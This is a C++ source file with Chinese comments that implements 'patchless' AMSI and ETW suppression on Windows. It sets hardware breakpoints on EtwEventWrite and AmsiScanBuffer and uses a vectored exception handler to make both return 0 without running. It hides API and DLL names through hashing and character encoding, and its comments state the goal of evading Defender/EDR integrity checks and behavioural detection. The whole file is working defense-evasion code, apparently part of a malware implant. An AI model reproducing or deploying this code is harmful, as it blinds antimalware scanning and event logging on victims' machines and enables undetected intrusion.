// ============================================================================
// Evasion.cpp —— patchless AMSI / ETW 抑制（硬件断点 + VEH）
//
// 与"往 ntdll/amsi 的代码段写字节"的区别：
//   * 一个字节都不改 -> 通过代码段完整性校验（Defender/EDR 会校验 ntdll、amsi 的 .text）
//   * 不产生"写代码段"的内核事件 -> 少两条行为特征
// 机理：
//   DR0 = ntdll!EtwEventWrite，DR1 = amsi!AmsiScanBuffer（执行断点，触发在函数入口、执行前）
//   命中时 VEH 收到 EXCEPTION_SINGLE_STEP，把 RIP 改成返回地址、RSP+8、RAX=0
//   -> 相当于函数被调用后立刻"返回 0"，ETW 不写事件、AMSI 返回 S_OK 但没扫。
//
// 编译开关：-DNO_AMSI_ETW_PATCH 完全关掉；-DLEGACY_AMSI_BYTEPATCH 退回旧的字节补丁。
// ============================================================================

#include <windows.h>
#include "Evasion.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "utils.h"


#ifndef NO_AMSI_ETW_PATCH
#ifndef LEGACY_AMSI_BYTEPATCH

static PVOID g_EtwTarget  = NULL;
static PVOID g_AmsiTarget = NULL;
static PVOID g_VehHandle  = NULL;
static volatile LONG g_Hits = 0;

typedef PVOID (NTAPI* pfnRtlAddVectoredExceptionHandler)(ULONG, PVOID);
typedef LONG  (NTAPI* pfnRtlContinue)(PCONTEXT, BOOLEAN);
typedef VOID  (NTAPI* pfnRtlCaptureContext)(PCONTEXT);

static pfnRtlAddVectoredExceptionHandler pRtlAddVEH = NULL;
static pfnRtlContinue                    pRtlContinue = NULL;
static pfnRtlCaptureContext              pRtlCapture = NULL;

/* 把一个执行断点装进当前线程的调试寄存器（DR0/DR1 各一个） */
static void ArmBreakpoints(void)
{
	CONTEXT ctx;
	memset(&ctx, 0, sizeof(ctx));
	ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

	if (!pRtlCapture)
		return;
	pRtlCapture(&ctx);

	if (g_EtwTarget) {
		ctx.Dr0 = (DWORD64)(ULONG_PTR)g_EtwTarget;
		ctx.Dr7 |= 0x1;                 /* L0 = 1，局部断点 0 使能 */
	}
	if (g_AmsiTarget) {
		ctx.Dr1 = (DWORD64)(ULONG_PTR)g_AmsiTarget;
		ctx.Dr7 |= 0x4;                 /* L1 = 1，局部断点 1 使能 */
	}

	if (pRtlContinue)
		pRtlContinue(&ctx, FALSE);      /* 应用调试寄存器并继续执行 */
}

static LONG NTAPI VexHandler(PEXCEPTION_POINTERS pEx)
{
	if (pEx->ExceptionRecord->ExceptionCode != (DWORD)0x80000004L)  /* STATUS_SINGLE_STEP */
		return EXCEPTION_CONTINUE_SEARCH;

	PVOID rip = (PVOID)(ULONG_PTR)pEx->ContextRecord->Rip;

	if (rip == g_EtwTarget || rip == g_AmsiTarget) {
		/* 模拟"调用后立刻返回 0"：不执行函数体 */
		pEx->ContextRecord->Rip = *(ULONG_PTR*)(ULONG_PTR)pEx->ContextRecord->Rsp;
		pEx->ContextRecord->Rsp += sizeof(ULONG_PTR);
		pEx->ContextRecord->Rax = 0;
		g_Hits++;
		return EXCEPTION_CONTINUE_EXECUTION;
	}

	/* 不是我们的断点：清掉单步标志后继续 */
	return EXCEPTION_CONTINUE_EXECUTION;
}

ULONG PatchlessGetHitCount(void)
{
	return (ULONG)g_Hits;
}

BOOL PatchlessAmsiEtw(void)
{
	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (!hNtdll)
		return FALSE;

	pRtlAddVEH   = (pfnRtlAddVectoredExceptionHandler)ApiWin->GetProcAddress(hNtdll, "RtlAddVectoredExceptionHandler");
	pRtlCapture  = (pfnRtlCaptureContext)ApiWin->GetProcAddress(hNtdll, "RtlCaptureContext");
	pRtlContinue = (pfnRtlContinue)ApiWin->GetProcAddress(hNtdll, "RtlContinue");
	if (!pRtlContinue)
		pRtlContinue = (pfnRtlContinue)ApiWin->GetProcAddress(hNtdll, "NtContinue");
	if (!pRtlAddVEH || !pRtlContinue)
		return FALSE;

	/* 目标一：ntdll!EtwEventWrite（按哈希取，不落明文函数名） */
	g_EtwTarget = GetSymbolAddress(hNtdll, HASH_FUNC_ETWEVENTWRITE);

	/* 目标二：amsi!AmsiScanBuffer —— amsi.dll 名按 HdChrA 编码 */
	{
		char amsiName[10];
		amsiName[0] = HdChrA('a'); amsiName[1] = HdChrA('m'); amsiName[2] = HdChrA('s');
		amsiName[3] = HdChrA('i'); amsiName[4] = HdChrA('.'); amsiName[5] = HdChrA('d');
		amsiName[6] = HdChrA('l'); amsiName[7] = HdChrA('l'); amsiName[8] = 0;
		for (int i = 0; i < 8; i++)   /* 只解有效字符，别把结尾 0 也异或掉 */
			amsiName[i] = HdChrA(amsiName[i]);

		HMODULE hAmsi = ApiWin->LoadLibraryA(amsiName);
		if (hAmsi)
			g_AmsiTarget = GetSymbolAddress(hAmsi, HASH_FUNC_AMSISCANBUFFER);
	}

	if (!g_EtwTarget && !g_AmsiTarget)
		return FALSE;

	g_VehHandle = pRtlAddVEH(1 /*FIRST*/, (PVOID)VexHandler);
	if (!g_VehHandle)
		return FALSE;

	ArmBreakpoints();

	return TRUE;
}

#endif /* LEGACY_AMSI_BYTEPATCH */
#endif /* NO_AMSI_ETW_PATCH */
